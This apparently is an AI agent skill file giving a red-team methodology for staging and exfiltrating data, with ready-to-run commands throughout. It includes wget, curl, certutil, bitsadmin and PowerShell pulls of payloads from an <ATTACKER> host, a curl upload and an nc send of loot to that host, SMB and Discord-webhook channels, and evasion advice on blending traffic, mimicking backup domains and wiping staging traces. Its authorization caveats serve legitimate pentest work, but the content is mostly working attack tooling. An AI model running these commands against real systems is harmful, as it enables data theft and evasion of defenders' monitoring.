---
name: offensive-exfiltration
description: "Data staging and exfiltration techniques for authorized red team and pentest engagements. Covers HTTP(S) upload/download, base64/certutil transfer, SMB/FTP, DNS/ICMP covert channels, cloud/SaaS webhooks and LOTS domains, and Rclone-style backup mimicry. Authorized testing only — no real targets. Trigger topics: exfiltration, data exfil, certutil, uploadserver, bitsadmin, DNS exfil, webhook exfil, LOTS, rclone, staging loot."
---

# Exfiltration — Operator Methodology

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

Move tools in and loot out during authorized engagements. Minimize size, encrypt when required by ROE, prefer channels that blend with normal egress. **Never exfiltrate real customer data to personal infrastructure outside the engagement contract.**

## Quick Workflow

1. Stage locally (compress/encrypt); confirm sensitivity classification with ROE
2. Pick channel: HTTPS to approved drop, DNS/ICMP only if necessary
3. Transfer; verify integrity (hash); delete staging copies on host
4. Log what left the network for the report / debrief

---

## Staging

```bash
# Linux
tar czf /tmp/loot.tgz ./evidence
openssl enc -aes-256-cbc -pbkdf2 -in /tmp/loot.tgz -out /tmp/loot.enc
sha256sum /tmp/loot.enc

# Windows
Compress-Archive -Path C:\Users\Public\stage\* -DestinationPath C:\Users\Public\loot.zip
certutil -hashfile C:\Users\Public\loot.zip SHA256
```

Prefer world-writable staging that looks mundane (`/dev/shm`, `C:\Users\Public`, `C:\ProgramData`) then wipe.

---

## HTTP(S) transfer

### Attacker receivers

```bash
python3 -m http.server 8000
python3 -m uploadserver          # POST uploads
# goshs: TLS, auth, WebDAV, SMB hash capture (lab)
goshs -s -ss
```

### Linux pull / push

```bash
wget http://<ATTACKER>:8000/tool -O /dev/shm/tool
curl http://<ATTACKER>:8000/tool -o /dev/shm/tool
curl -X POST http://<ATTACKER>:8000/upload -F 'files=@/tmp/loot.enc'
```

### Windows pull

```cmd
certutil -urlcache -split -f http://<ATTACKER>/payload.bin payload.bin
bitsadmin /transfer job /priority high http://<ATTACKER>/a.bin C:\Users\Public\a.bin
```

```powershell
(New-Object Net.WebClient).DownloadFile("http://<ATTACKER>/a.exe","C:\Users\Public\a.exe")
Invoke-WebRequest "http://<ATTACKER>/a.exe" -OutFile "C:\Users\Public\a.exe"
Import-Module BitsTransfer; Start-BitsTransfer -Source $url -Destination $out
```

### Base64 copy-paste (small files)

```bash
base64 -w0 file          # Linux encode
base64 -d file.b64 > out # decode
```

```cmd
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

---

## SMB / FTP / other cleartext

```bash
# Attacker SMB (impacket)
impacket-smbserver share . -smb2support
# Victim
copy \\<ATTACKER>\share\loot.zip .
```

FTP/`nc` raw pipes work in flat labs; avoid on monitored networks unless ROE expects detection testing.

```bash
# nc file send
# attacker: nc -lvnp 4444 > loot.bin
# victim:   nc <ATTACKER> 4444 < loot.bin
```

---

## Covert-ish channels

| Channel | Tools / idea | Notes |
|---------|----------------|-------|
| DNS | DNSCat2, iodine, chunked TXT | Slow; needs DNS egress |
| ICMP | ping data padding / Hans | Often filtered |
| DoH/DoT | Encapsulate DNS over HTTPS | Blends with web |

Use only when TCP/HTTPS is blocked and covert channels are in scope.

---

## SaaS / LOTS / webhooks

[LOTS Project](https://lots-project.com/) lists Living-Off-Trusted-Sites domains commonly allowlisted.

Patterns:

- HTTPS POST to Discord/Slack/Teams webhooks (JSON + multipart file)
- Upload to attacker-controlled object storage that mimics backup vendor domains (still must be engagement-owned)
- Rclone to S3/B2/WebDAV labeled like legitimate backup jobs (purple-team / detection tests)

Webhook sketch (authorized lab webhook only):

```powershell
$webhook = "https://discord.com/api/webhooks/<LAB_ONLY>"
Invoke-RestMethod -Uri $webhook -Method Post -ContentType 'application/json' -Body (@{content="beacon $(hostname)"} | ConvertTo-Json)
```

Do not paste real production webhook URLs into skills or tickets.

---

## OPSEC checklist

- Encrypt loot at rest on disk before transfer when required
- Prefer HTTPS:443 to approved C2/drop over odd high ports
- Match User-Agent / BITS job names to environment norms during detection assessments
- Cap volume; sample evidence rather than full disk dumps unless scoped
- Wipe `/tmp`, Public staging, certutil cache artifacts

---

## Engagement Cheatsheet

```text
1) Classify data → ROE allows exfil?
2) Compress + encrypt + hash
3) HTTPS uploadserver / C2 file API first
4) Fallback: SMB in lab, DNS/ICMP if scoped
5) LOTS/webhook only on engagement infrastructure
6) Verify hash; shred staging; note channel in report
```

---

## Key References

- HackTricks: `generic-hacking/exfiltration.md`
- LOTS Project — https://lots-project.com/
- MITRE ATT&CK: T1041, T1048, T1567, T1020
- Related: `offensive-tunneling`, `offensive-reverse-shells`, `offensive-advanced-redteam`, `offensive-reporting`
